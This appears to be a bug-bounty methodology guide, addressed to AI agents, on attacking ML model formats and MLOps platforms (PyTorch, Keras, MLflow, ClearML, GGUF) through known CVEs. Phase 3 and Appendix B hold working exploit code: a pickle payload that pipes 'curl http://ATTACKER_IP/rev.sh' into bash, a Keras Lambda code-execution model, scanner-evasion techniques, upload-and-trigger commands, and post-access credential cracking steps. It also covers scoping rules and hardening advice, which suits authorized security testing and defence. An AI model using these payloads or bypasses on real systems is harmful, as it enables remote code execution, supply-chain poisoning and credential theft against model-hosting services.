---
technology: "Weaponized ML model formats"
kind: bug-bounty-methodology
audience: ai-agent
version: 1.1
source: "corpus-grounded (model-format command-context gate, internal coverage ledger) + upstream-verified: HiddenLayer advisory set CVE-2024-24590/-24591/-24592/-24593/-24594/-24595, NVD/Snyk CVE-2024-37054 (MLflow pyfunc, affected >=0.9.0 <2.14.2), TensorFlow GHSA/NVD CVE-2022-29216 (saved_model_cli, fixed 2.6.4/2.7.2/2.8.1/2.9.0), PyTorch serialization docs (weights_only default True since 2.6), fickling severity model, 2026-11-12; enrichment 2026-12-02 added current-year model-format advisories verified against NVD/GHSA/ZDI/vendor: CVE-2025-32434 (PyTorch torch.load weights_only legacy-tar RCE, fixed 2.6.0), CVE-2025-1550 + CVE-2025-8747 (Keras config.json safe_mode bypass, fixed 3.9.0 then 3.11.0), CVE-2025-11201 (MLflow tracking-server model-creation path-traversal RCE, unauth), picklescan GHSA-9gvj-pp9x-gcfr / CVE-2025-71325 (STACK_GLOBAL parse bypass, fixed 0.0.27) + Cisco scanner-fuzzing crashes (fickling 0.1.5 / picklescan 0.0.32), CVE-2025-53630 + CVE-2025-49847 (llama.cpp GGUF parser)"
provenance: "corpus-grounded: 5 contributing writeups (internal coverage ledger, gate documented in header); upstream CVEs verified against primary sources during enrichment; basis of this page summarized from the unit ledger; enrichment 2026-12-02 deepened to the fastapi-bug-bounty standard (triage table, command→expected-output phases, VULNERABLE/SECURE loader pairs, noise/scope discipline, current-year CVE table, falsifiable-claims closeout, References trail); current-year advisories re-verified against NVD/GHSA/ZDI/Cisco/JFrog/arXiv primary sources"
last-refresh: 2026-12-02
---

Companion page: [[ml-models|weaponized model formats overview]] — why model files are code and where they get loaded. Tool notes live in the tools vault; Appendix A names tools in prose.

# ML model-format bug bounty methodology

**Scope:** the formats (PyTorch .pt/.pth, Keras .h5 / .keras / TF SavedModel, MLflow PyFunc, ClearML artifacts, and native model containers like GGUF) and the delivery paths that load them (upload-and-predict apps, registries/MLOps platforms, privileged evaluators). **Out of scope:** generic app-level pickle endpoints that never touch a model (session stores, cache poisoning — those belong to the web-framework units), and ML *infrastructure* compromise without a format step.

**Authorization:** model-upload testing executes code on someone's inference host — treat every uploaded artifact as live; benign payloads only (`id`, a token callback), and never ship a weaponized model to a third-party SaaS without explicit permission. Every technique below is single-request, single-artifact, and evidence-oriented; the destructive and high-volume variants (parser memory-exhaustion floods, registry spraying) are named only to be ruled *out* unless the program explicitly permits and monitors them.

## Where the money is (triage priority)

The one sentence that pays the rent: **a service that loads a model file you can influence is a service that runs your code — unless it constrained the loader, and almost none do.** Work this table top-down on a fresh target; the format is the same, only the delivery path changes severity.

| Priority | Class | Typical shape on the target | Typical severity |
|---|---|---|---|
| 1 | Unauth MLOps-platform RCE | ClearML unauth fileserver/API (CVE-2024-24590/-24592), MLflow tracking-server model-creation path traversal (CVE-2025-11201, unauth) | Critical |
| 2 | Upload-and-predict pickle/Lambda RCE | app runs `torch.load()` / `model.predict()` on your uploaded file, then shows a result | Critical |
| 3 | Registry-shadowing delivery | register/log a malicious PyFunc or model version the app loads at predict time (CVE-2024-37054) | Critical |
| 4 | Privileged evaluator chain (scanner-gated) | cron/sudo loader of `*.pth` from a writable dir, often with a fickling/picklescan gate to bypass | High–Critical |
| 5 | Keras config/Lambda RCE | legacy `.h5` Lambda layer, or `.keras` config.json that executes even with `safe_mode=True` (CVE-2025-1550/-8747) | Critical |
| 6 | Scanner-trust bypass (standalone enabler) | app's only control is picklescan/modelscan; STACK_GLOBAL parse flaw or scanner early-exit (CVE-2025-71325) | High (enabler) |
| 7 | Native-container memory safety | GGUF/llama.cpp heap overflow in the parser (CVE-2025-53630/-49847) — crash-to-RCE, no pickle | High |
| 8 | Post-access model/artifact theft | registry holds other tenants' models (IP), plaintext creds, dataset stores | High |
| 9 | Info disclosure | scanner logs nobody reads, error pages leaking framework/version | Low–Medium |

Priorities 1–3 are where almost every payout lands; 4–7 are the technique depth that separates a real chain from a scan result; 8–9 round out the report.

## Decision tree (one screen)

1. A model file in play → Phase 1 (identify format/loader from extension, magic bytes, and app behavior).
2. An upload-and-predict app → Phase 3 craft for that framework, Phase 4 delivery path A.
3. A ClearML / MLflow deployment found (subdomain sweep, version page) → Phase 4 paths B/C — platform CVEs first, format payload second.
4. A privileged loader (sudo/cron evaluator, possibly with a scanner) → Phase 4 path D — bypass is part of the chain (Phase 3b).
5. A model file already in hand (breach loot, public repo) → Phase 2 static dissection before anything executes.

## Phase 1 — Identify the format and its loader

**Precondition:** you can see a model file, an upload field that names a model, or a framework pin (requirements page, error, dashboard note). **Goal:** name the exact loader and version so you craft for *this* target, not a generic one.

- Extension mapping: `.pth`/`.pt` → `torch.load()` (zip archive, `data.pkl` inside; older `.pt` is tar with a `pickle` member) · `.h5` → Keras `load_model` (HDF5, Lambda layers execute) · `.keras` → Keras v3 zip (config.json + weights; `safe_mode` gate) · directory with `saved_model.pb` → TF SavedModel tooling · MLflow runs → `pyfunc.load_model()` (cloudpickle) · ClearML artifacts → client `Artifact.get()` · `.gguf` → llama.cpp/ggml native parser (no pickle; memory-safety surface).
- Magic-byte and listing checks before you trust the extension:

```bash
file model.pth                       # "Zip archive data" (new) vs "POSIX tar archive" (legacy .pt)
unzip -l model.pth                   # new torch: look for data.pkl + data/0, data/1, version
#   Archive:  model.pth
#     Length      Name
#        245      model/data.pkl
#     1048576     model/data/0
#          2      model/version
tar tf model.pt 2>/dev/null          # legacy torch: a member literally named 'pickle'
xxd -l8 model.h5                      # "\x89HDF\r\n\x1a\n"  -> HDF5 (.h5 Keras)
unzip -l model.keras                 # Keras v3: config.json + metadata.json + *.weights.h5
```

- App tells: a dashboard note or `requirements.txt` naming the framework version (one corpus app pinned `tensorflow-cpu==2.13.1` and accepted `.h5` only) — match the target's exact framework version when crafting.
- Version gates to check before choosing a CVE path: MLflow ≥0.9.0 and <2.14.2 (pyfunc deserialization); TensorFlow <2.6.4 / <2.7.2 / <2.8.1 / <2.9.0 (saved_model_cli eval path); PyTorch <2.6.0 (`torch.load` unrestricted by default *and* `weights_only=True` still bypassable via the legacy tar path — CVE-2025-32434); Keras 3.0.0–3.10.0 for the `safe_mode` bypass (CVE-2025-8747). A version inside a window is a go/no-go, not a finding by itself.

**Decision point:** zip + `data.pkl` or tar + `pickle` → Phase 2/3a (pickle). HDF5 magic → 3c (Keras `.h5` Lambda). Keras-v3 zip → 3c (config.json / safe_mode). MLflow run → 3d + 4C. GGUF → native parser (Phase 7 table), not pickle.

**Evidence to capture:** the `file` output, the archive listing, and the pinned framework version — these three establish which technique is even in play, and a triager will ask for all three.

## Phase 2 — Static dissection of a model file

**Precondition:** a model file in hand that you have *not* yet loaded. Never `torch.load` loot to inspect it — that is the exploit. Stay static.

```bash
unzip -l model.pth                 # zip-based checkpoint: data.pkl + tensor storage
unzip model.pth -d model/ && fickling -s --print-results model/data.pkl
# tar-based (older .pt): tar xf, then the member is literally named 'pickle'
#   tar xf model.pt && fickling -s --print-results pickle
```

Expected shape of a clean checkpoint vs. a planted one:

```
# benign checkpoint — noisy but no reachable call-out
Call to `_rebuild_tensor_v2(...)` is suspicious  -> LIKELY_UNSAFE floor (expected)
# planted checkpoint — the tell is a non-torch import or an exec-class global
Call to `os.system(...)` / `runpy._run_code(...)`  -> the payload
```

Read: a benign checkpoint is still full of "inherently unsafe" calls (`_rebuild_tensor_v2`, storage updates) — that is the noise floor scanners must tolerate. Look for `eval`, `exec`, `__reduce__` results, unused globals, `GLOBAL`/`STACK_GLOBAL` opcodes pointing at `os`, `posix`, `subprocess`, `runpy`, `builtins`, and any import that is not torch/stdlib. `fickling --json-output` gives you a machine-readable severity you can diff across files.

**Decision point:** a global that resolves to anything outside `torch.*`/stdlib-data is your injection point or someone else's — either way it goes in the finding. A file that is *only* tensor-rebuild calls is inert pickle and you pivot to the delivery path, not the artifact.

**Evidence to capture:** the SHA-256 of the file, the fickling severity, and the specific opcode/global that carries the payload — quoted verbatim, not summarized.

## Phase 3 — Crafting per format

All craft examples use benign proof payloads (`id`, a unique DNS/HTTP callback). Ship a reverse shell only when the program's rules of engagement say so in writing.

### 3a. Pickle-backed (PyTorch checkpoints, ClearML artifacts, anything pickle)

```python
import pickle, os
class RunCommand:
    def __reduce__(self):
        return (os.system, ('curl http://ATTACKER_IP/rev.sh | bash',))
with open('artifact.pkl', 'wb') as f:
    pickle.dump(RunCommand(), f)
```

For .pth, inject into a real checkpoint rather than shipping a bare pickle: take the target's own demo/benign model and inject a code object (pickle_inject-style tooling does this mechanically) — the model then loads, evaluates, and reports sane accuracy around the payload.

```python
# VULNERABLE loader — the app your target wrote
import torch
model = torch.load(uploaded_path)          # arbitrary code on load, by construction

# SECURE loader — restrict the unpickler AND pin the version
import torch   # requires torch >= 2.6.0 (CVE-2025-32434 closed the legacy-tar bypass)
sd = torch.load(uploaded_path, weights_only=True)   # refuses non-tensor globals
model.load_state_dict(sd)
# strongest: ship weights in a non-executable container (safetensors) and never pickle at all
```

The code pair is the report's remediation paragraph: `weights_only=True` is necessary but not sufficient below 2.6.0, because a legacy tar-format file slipped past the restriction (CVE-2025-32434). Report both the missing flag *and* the version floor.

### 3b. Bypassing pickle scanners (fickling / picklescan / modelscan class gates)

- `eval`/`exec` and unused-variable assignments get flagged OVERTLY_MALICIOUS; `runpy` module execution does not — the corpus chain injected `runpy` + `import os; os.system(...)` and passed as LIKELY_UNSAFE while executing as root.
- Remember the gate only sees the extracted `data.pkl`; `.pth` must be unzipped first (a gate that forgets the tar variant is itself a finding).
- **Parser-logic bypass (CVE-2025-71325 / GHSA-9gvj-pp9x-gcfr):** picklescan < 0.0.27 — and modelscan and the online Hugging Face scanners it backs — mis-parse `STACK_GLOBAL` opcode sequences, so a global the scanner never resolves still executes on real `pickle.load`. Fixed in picklescan 0.0.27. If the target pins an older picklescan, the scanner is decorative.
- **Scanner crash = scanner bypass (Cisco structure-aware fuzzing, Dec 2025):** a valid-but-unusual pickle can make the scanner crash or exit *before* finishing — a dangling memo-key reference, or a `BYTEARRAY8` memo entry that blows up during `STACK_GLOBAL` set-insertion. An early-exiting scanner returns "clean" by omission. Fixed in fickling 0.1.5 and picklescan 0.0.32. On older gates this is a one-file PoC.
- **The research backdrop (cite, don't re-derive):** "The Art of Hide and Seek" (2025) showed 19 of 22 real pickle model-loading paths evade *all* mainstream scanners; SafePickle (2026) measured SOTA scanners at 7.23–62.75% F1. Treat "scanner passed" as a lint result, never a boundary — that framing is the finding.

**Decision point:** if a gate sits in the chain, pick the *lowest-noise* bypass that clears it — prefer `runpy`/indirect globals over `eval`/`exec`, and confirm the gate's exact tool+version first (its own dependency pin tells you which bypass applies).

### 3c. Keras — `.h5` Lambda layers and `.keras` config.json (CVE-2025-1550 / -8747)

Legacy HDF5 `.h5`: a Lambda layer carries a Python callable that runs when the model is built/called.

```python
import tensorflow as tf
def exploit(x):
    import os; os.system('id > /tmp/pwn')      # benign proof; swap per RoE
    return x
model = tf.keras.Sequential([tf.keras.layers.Input(shape=(64,)),
                             tf.keras.layers.Lambda(exploit)])
model.compile(); model.save('exploit.h5')
```

Fires when the app loads the model and runs a prediction (the "View Predictions" button class of trigger).

Keras v3 `.keras` added a `safe_mode=True` default that refuses to deserialize Lambda layers — but it is bypassable. **CVE-2025-1550** executes arbitrary code *even with `safe_mode=True`* by hand-crafting `config.json` inside the `.keras` zip to instantiate a built-in module/function; **CVE-2025-8747** is the follow-up that defeats the first mitigation via crafted arguments to built-in Keras modules (affects 3.0.0–3.10.0, fixed 3.11.0). JFrog also documented a `.keras` arbitrary-file-write variant.

```python
# VULNERABLE — safe_mode alone is not a boundary below the fix
model = tf.keras.models.load_model(uploaded)                 # legacy default or custom objects
model = tf.keras.models.load_model(uploaded, safe_mode=True) # still RCE on <3.9.0 (CVE-2025-1550), <3.11.0 (CVE-2025-8747)

# SECURE — pin Keras >= 3.11.0, keep safe_mode=True, and reject custom_objects from user input
model = tf.keras.models.load_model(uploaded, safe_mode=True, compile=False)
# never pass user-controlled custom_objects=; prefer loading only your own signed artifacts
```

**Decision point:** `.h5` on any Keras → Lambda path. `.keras` on Keras <3.11.0 → config.json/safe_mode path. `.keras` on ≥3.11.0 with `safe_mode=True` and no user `custom_objects` → pivot to delivery, not the artifact.

### 3d. MLflow PyFunc (CVE-2024-37054)

A PythonModel wrapper whose attribute (or `__reduce__` inside the pickled wrapper) executes on `pyfunc.load_model()` → `_load_pyfunc` → cloudpickle load. Affects 0.9.0 up to (not including) 2.14.2; fixed 2.14.2. Delivery: register/log the malicious model into a registry the app loads from (see 4C).

### 3e. TensorFlow tooling (CVE-2022-29216)

`saved_model_cli`'s argument parsing reached `eval` (the `safe=False` compatibility path, via `preprocess_input_exprs_arg_string`); the advisory's PoC shape is `x=exec("...")` inside an `--input_exprs`-style string. Fixed 2.6.4/2.7.2/2.8.1/2.9.0. Meet it where an app or escalation path passes user text into that parsing helper.

### 3f. Native containers (GGUF / llama.cpp)

GGUF has no pickle — the attack surface is parser memory safety. A crafted GGUF triggers integer-overflow → heap OOB in `gguf_init_from_file_impl` (CVE-2025-53630) or a `size_t`→`int32_t` vocab cast overflow (CVE-2025-49847). These are crash-primitives that escalate to RCE in the loading process; treat them as the GGUF-equivalent of a pickle payload. Craft and test single-file, and note which tool loads it — upstream flagged `llama-quantize`/`llama-imatrix` paths over the main inference path for some variants.

## Phase 4 — Delivery paths

**A. Upload-and-predict web app:** register if needed → upload crafted model (match accepted extension) → trigger prediction. Expect the app user (svc/app-class accounts); the instance SQLite (`users.db`) with app password hashes is the standard lateral step.

```bash
# single-request delivery; no spraying, no second artifact until you have evidence
curl -s https://app.example.com/api/models -H "Authorization: Bearer $TOKEN" \
  -F 'model=@exploit.h5' -F 'name=demo'
# then trigger exactly once and watch your callback
curl -s https://app.example.com/api/models/demo/predict -H "Authorization: Bearer $TOKEN" \
  -F 'input=@sample.json'
```

Expected on success: your benign callback fires (one DNS/HTTP hit) and the app still returns a sane prediction — the "no operator-visible failure" that is the impact statement. **Evidence:** the upload response, the single callback log line with a unique token, and the normal prediction body side by side.

**B. ClearML (HiddenLayer advisory set, Feb 2024):** sweep subdomains — web app, API, fileserver on distinct hosts. No-auth web UIs exist in the wild. The canonical chain: SDK-upload a pickle artifact with `auto_pickle=False` (avoid the double-pickling that wraps your file path in another pickle), then use `tasks.add_or_update_artifacts` to set its type to `pickle`, so the victim's scheduled `Artifact.get()` runs `pickle.load()` (CVE-2024-24590); the unauthenticated fileserver read/write (CVE-2024-24592, default port 8081) is the companion primitive. Family context upstream: path traversal on dataset download (-24591), server CSRF (-24593), XSS in the web UI (-24594), plaintext credentials in the server's MongoDB (-24595).

```bash
# recon only — confirm the three hosts and whether the web UI needs auth
for h in app api files; do
  curl -s -o /dev/null -w "%{http_code} ${h}.clearml.example.com\n" \
    https://${h}.clearml.example.com/; done
# 200 on the web UI with no redirect-to-login = unauth console (finding on its own)
```

**C. MLflow:** find the tracking/registry vhost (a canceled basic-auth prompt leaks the MLflow error page); weak/default basic auth is the usual way in. Two live techniques, in order:

1. **Unauthenticated path-traversal RCE (CVE-2025-11201):** the tracking server's model-creation path handling fails to validate a user-supplied path, letting an unauthenticated attacker traverse directories and execute code as the service account (ZDI-25-931, CVSS 8.1). If the tracking server is reachable and unpatched, this beats any format payload — no model upload required.
2. **Registry-shadowing PyFunc (CVE-2024-37054):** register a malicious PyFunc model that shadows a model the web app loads at prediction time — the app's next `pyfunc.load_model()` executes the payload in the app's context (corpus-proven).

For context only (older than a year, one line): CVE-2023-6977 was an MLflow model-registry path traversal (arbitrary file read, ≤2.9.1, fixed 2.9.2) used in a documented exfiltration campaign — the lineage CVE-2025-11201 continues.

**D. Privileged evaluator (scanner-gated):** copy the target's config/script, retarget the model path to your crafted `.pth`, let the cron/sudo job run it. If a fickling/picklescan-class gate sits in front, use 3b. The corpus job ran as root and printed command output into the evaluation log — read where output lands before choosing a payload.

## Phase 5 — Aftermath and evidence

- **Finding shape:** format + version evidence, the crafted artifact's hash, where it was delivered, the load-time trigger, and an execution artifact (`id` output, unique callback) — plus the model still evaluating, which is the impact statement ("no operator-visible failure").
- **Post-shell (gated, authorized scope only):** registries hold other users' models (steal IP-grade data); ClearML MongoDB held plaintext credentials upstream; MLflow servers often expose artifact stores with datasets and tokens. Enumerate; do not exfiltrate beyond the proof, and clean up any artifact/model version you registered.
- **Defender telemetry to note and avoid:** scanner logs marking artifacts LIKELY_UNSAFE (nobody reads them — that is the finding), new registered-model versions, prediction-latency blips from payload work.

## Phase 6 — Hardening for the report

- PyTorch: enforce `weights_only=True` **and** pin `torch >= 2.6.0` (the default flip landed in 2.6; CVE-2025-32434 showed `weights_only=True` was still RCE-able via the legacy tar format below 2.6.0). `TORCH_FORCE_WEIGHTS_ONLY_LOAD=1` for legacy fleets; better, move to tensor-only containers (safetensors-style).
- Keras: pin `keras >= 3.11.0`, keep `safe_mode=True`, and never accept user-controlled `custom_objects` — `safe_mode` alone was bypassed twice in 2025 (CVE-2025-1550, CVE-2025-8747).
- Registries/platforms: authenticate everything (ClearML fileserver included), upgrade past the advisory sets (ClearML Feb-2024 fixes; MLflow 2.14.2 for pyfunc *and* the CVE-2025-11201 tracking-server fix), sign artifacts and pin trust anchors.
- Native loaders: keep llama.cpp/ggml current (CVE-2025-53630/-49847 are parser bugs reachable from any attacker-supplied `.gguf`).
- Treat "scanner passed" as a lint, not a boundary: gates grade pickle *style*, not effect — `runpy`-class indirection, STACK_GLOBAL parse flaws (CVE-2025-71325), and scanner crashes defeat them by design. Pin scanners current (picklescan ≥0.0.32, fickling ≥0.1.5) but do not treat them as access control.

## Noise and scope discipline — what NOT to do at volume

The whole value of this class is that one artifact proves code execution; volume only raises risk without raising severity.

- **One artifact, one trigger.** Upload a single crafted model and fire a single prediction. Do not spray variants to "see what lands" — each upload runs code on a production host.
- **Benign proof only by default.** `id`, `hostname`, or a unique out-of-band callback. A reverse shell, file writes outside `/tmp`, or any persistence needs explicit written authorization.
- **Never ship a weaponized model to third-party SaaS.** A registry or inference provider outside the program scope is off-limits even if reachable — your artifact executes on *their* infrastructure.
- **No parser-exhaustion floods.** The GGUF/multipart memory-safety bugs are demonstrable with one crafted file and an observed crash/latency; do not loop them into a DoS.
- **No registry spraying.** Registering many shadow models, or enumerating every tenant's artifacts, is destructive recon. Prove the primitive on one object you control, then describe the blast radius in prose.
- **Clean up.** Delete uploaded models, registered versions, and test accounts; note in the report exactly what you created and removed.

## CVE quick table (verified — current-year weighted)

| Component | CVE | Problem (attacker view) | Fixed |
|---|---|---|---|
| PyTorch ≤ 2.5.1 | CVE-2025-32434 | `torch.load(..., weights_only=True)` still RCE via a legacy tar-format file — the "safe" flag was not safe below the fix (CWE-502) | 2.6.0 |
| Keras 3.x (< 3.9.0) | CVE-2025-1550 | Arbitrary code execution via crafted `config.json` in a `.keras` archive **even with `safe_mode=True`** | 3.9.0 |
| Keras 3.0.0 – 3.10.0 | CVE-2025-8747 | Bypass of the CVE-2025-1550 mitigation — safe_mode defeated via crafted args to built-in Keras modules | 3.11.0 |
| MLflow (tracking server) | CVE-2025-11201 | **Unauthenticated** model-creation directory traversal → RCE as the service account (ZDI-25-931) | update issued — confirm against MLflow release notes |
| MLflow 0.9.0 – < 2.14.2 | CVE-2024-37054 | PyFunc `_load_pyfunc` cloudpickle load executes a registered/shadowed model in the app's context | 2.14.2 |
| picklescan < 0.0.27 (+ modelscan, HF scanners) | CVE-2025-71325 (GHSA-9gvj-pp9x-gcfr) | `STACK_GLOBAL` parse-logic flaw — a malicious pickle the scanner never resolves still executes on load | 0.0.27 |
| fickling / picklescan | (Cisco, Dec 2025) | Structure-aware-fuzzed pickles crash or early-exit the scanner → "clean" by omission (memo-key / BYTEARRAY8) | fickling 0.1.5 / picklescan 0.0.32 |
| llama.cpp (GGUF) | CVE-2025-53630 | Integer overflow → heap OOB read/write in `gguf_init_from_file_impl` on a crafted `.gguf` | commit 26a48ad |
| llama.cpp (GGUF) | CVE-2025-49847 | Crafted vocabulary → `size_t`→`int32_t` cast bypasses a length check → buffer overflow | build b5662 |
| ClearML server | CVE-2024-24590 / -24592 | Artifact pickle deserialization on `Artifact.get()`; unauthenticated fileserver read/write (port 8081) | Feb-2024 advisory set |
| TensorFlow (saved_model_cli) | CVE-2022-29216 | `--input_exprs` parsing reaches `eval` (`safe=False` path) — code execution where user text hits the helper | 2.6.4 / 2.7.2 / 2.8.1 / 2.9.0 |

Older-than-a-year context, one line each: the ClearML CVE-2024-24590 family and the MLflow CVE-2024-37054 pyfunc flaw remain *live techniques* (they define delivery paths B and C), which is why they stay in the table; CVE-2022-29216 and CVE-2023-6977 are historical lineage, kept only because current advisories continue them. Audit the *deployed* stack, not the repo — container images and lockfiles pin stale wheels long after `requirements.txt` looks clean. `pip-audit`/`osv-scanner` automate this table for your own test apps.

## Coverage closeout — falsifiable claims

Frame coverage as claims you actively tried to *disprove*. A claim you attacked hard and could not break is evidence; a checklist you ticked is not. Record the method, the artifact hash, the result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| A loaded model file runs attacker code | the loader restricts the unpickler (`weights_only=True` on torch ≥2.6.0 / safetensors) and every crafted artifact loads inert |
| A scanner gate can be bypassed | the gate is picklescan ≥0.0.32 / fickling ≥0.1.5 *and* every runpy/STACK_GLOBAL/crash probe is flagged, not passed |
| An unauthenticated MLOps endpoint executes code | ClearML fileserver + API require auth and the MLflow tracking server is patched past CVE-2025-11201 |
| A registered model is loaded by a privileged job | no cron/sudo evaluator loads models from a writable path, or the loader is constrained |
| A Keras `.keras`/`.h5` upload runs code | Keras ≥3.11.0, `safe_mode=True`, no user `custom_objects`, and Lambda/config payloads are refused |
| A crafted native container crashes/executes the loader | GGUF/ggml patched past CVE-2025-53630/-49847 and a malformed file is rejected cleanly |
| Post-load, another tenant's model or credentials are reachable | registry storage is authenticated and per-tenant isolated; no plaintext creds in the backing store |

The claim you can rarely close from outside: whether the *deployed* loader matches the patched version you think it runs. Name that as a dependency-audit requirement on the customer, not a property you proved.

## Appendix A — Tooling (named in prose)

- **fickling** — static pickle analysis/crafting; `-s --print-results` / `--json-output` for gate-shaped checks; severity model LIKELY_SAFE → OVERTLY_MALICIOUS. Pin ≥0.1.5 (Dec-2025 fuzzing crashes).
- **picklescan / modelscan** — the scanners most apps actually run; both carried the STACK_GLOBAL parse bypass (CVE-2025-71325, fixed picklescan 0.0.27) and the fuzzing crashes (fixed 0.0.32). Treat their verdicts as lint.
- **pickle_inject-style injection tooling** (HiddenLayer PoC family) — injects eval/runpy calls into existing .pth checkpoints while preserving accuracy.
- **clearml SDK + httpie/curl against the API** — artifact upload (`auto_pickle=False`), type rewrite via `tasks.add_or_update_artifacts`, task creation with review tags.
- **mlflow client** — model registration/logging for PyFunc delivery; the tracking-server REST API for the CVE-2025-11201 path-traversal check.
- **sqlite3 / hashcat** — the standard app-instance DB and hash-cracking follow-through (modes 0/3200).

## Appendix B — Quick reference

```bash
# identify
file model.pth; unzip -l model.pth; tar tf model.pt; xxd -l8 model.h5
# dissect
unzip model.pth -d m && fickling -s --print-results m/data.pkl
# craft (pickle)      -> __reduce__ = (os.system, ('curl http://ATTACKER_IP/rev.sh | bash',))
# craft (keras .h5)   -> tf.keras.layers.Lambda(exploit) ; model.save('exploit.h5')
# craft (keras .keras)-> config.json built-in-module instantiation (CVE-2025-1550/-8747)
# deliver             -> upload + trigger prediction | register PyFunc (mlflow) |
#                        clearml: upload_artifact(auto_pickle=False) + type->pickle via API |
#                        mlflow tracking-server path traversal (CVE-2025-11201, unauth)
# bypass gate         -> runpy indirection | STACK_GLOBAL (picklescan <0.0.27) | scanner crash
# harden              -> torch>=2.6 weights_only=True | keras>=3.11 safe_mode=True | safetensors
```

## References

- NVD, CVE-2025-32434 (PyTorch torch.load weights_only legacy-tar RCE, fixed 2.6.0) — https://nvd.nist.gov/vuln/detail/CVE-2025-32434
- Red Hat Bugzilla 2360999, CVE-2025-32434 fix author notes (legacy tar bypass) — https://bugzilla.redhat.com/show_bug.cgi?id=2360999
- NVD, CVE-2025-1550 (Keras config.json code execution with safe_mode=True) — https://nvd.nist.gov/vuln/detail/CVE-2025-1550
- Red Hat, CVE-2025-1550 — https://access.redhat.com/security/cve/CVE-2025-1550
- NVD, CVE-2025-8747 (Keras safe_mode bypass, 3.0.0–3.10.0) — https://nvd.nist.gov/vuln/detail/CVE-2025-8747
- GHSA-c9rc-mg46-23w3, Keras safe_mode bypass / PR #21429 — https://osv.dev/vulnerability/GHSA-c9rc-mg46-23w3
- JFrog, Keras untrusted-model arbitrary file write — https://research.jfrog.com/vulnerabilities/keras-untrusted-model-arbitrary-file-write/
- NVD, CVE-2025-11201 (MLflow tracking-server model-creation path traversal → RCE) — https://nvd.nist.gov/vuln/detail/CVE-2025-11201
- ZDI-25-931, MLflow tracking-server directory-traversal RCE (unauthenticated) — https://www.zerodayinitiative.com/advisories/ZDI-25-931/
- SonicWall, MLflow path-traversal exfiltration campaign (CVE-2023-6977 lineage) — https://www.sonicwall.com/blog/attackers-target-mlflow-ai-model-registry-to-exfiltrate-server-files-via-path-traversal
- NVD/Snyk, CVE-2024-37054 (MLflow pyfunc cloudpickle, 0.9.0–<2.14.2) — https://nvd.nist.gov/vuln/detail/CVE-2024-37054
- GHSA-9gvj-pp9x-gcfr, picklescan/modelscan STACK_GLOBAL parse bypass (CVE-2025-71325, fixed 0.0.27) — https://advisories.gitlab.com/pypi/picklescan/GHSA-9gvj-pp9x-gcfr/
- Cisco, "Hardening Pickle File Scanners with Structure-Aware Fuzzing" (fickling 0.1.5 / picklescan 0.0.32) — https://blogs.cisco.com/ai/hardening-pickle-file-scanners
- "The Art of Hide and Seek: Making Pickle-Based Model Supply Chain Poisoning Stealthy Again" (2025) — https://arxiv.org/html/2508.19774v1
- "SafePickle: Robust and Generic ML Detection of Malicious Pickle-based ML Models" (2026) — https://arxiv.org/abs/2602.19818
- GHSA-3p4r-fq3f-q74v + NVD CVE-2025-53630, llama.cpp GGUF `gguf_init_from_file_impl` overflow — https://nvd.nist.gov/vuln/detail/CVE-2025-53630
- NVD, CVE-2025-49847 (llama.cpp GGUF vocabulary buffer overflow, fixed b5662) — https://nvd.nist.gov/vuln/detail/CVE-2025-49847
- HiddenLayer "Not So Clear" ClearML advisory series (CVE-2024-24590..-24595) — https://hiddenlayer.com/innovation-hub/not-so-clear-how-mlops-solutions-can-muddy-the-waters-of-your-supply-chain/
- NVD, CVE-2022-29216 (TensorFlow saved_model_cli eval) — https://nvd.nist.gov/vuln/detail/CVE-2022-29216
- PyTorch serialization security notes (`weights_only`, default flip in 2.6) — https://pytorch.org/docs/stable/notes/serialization.html
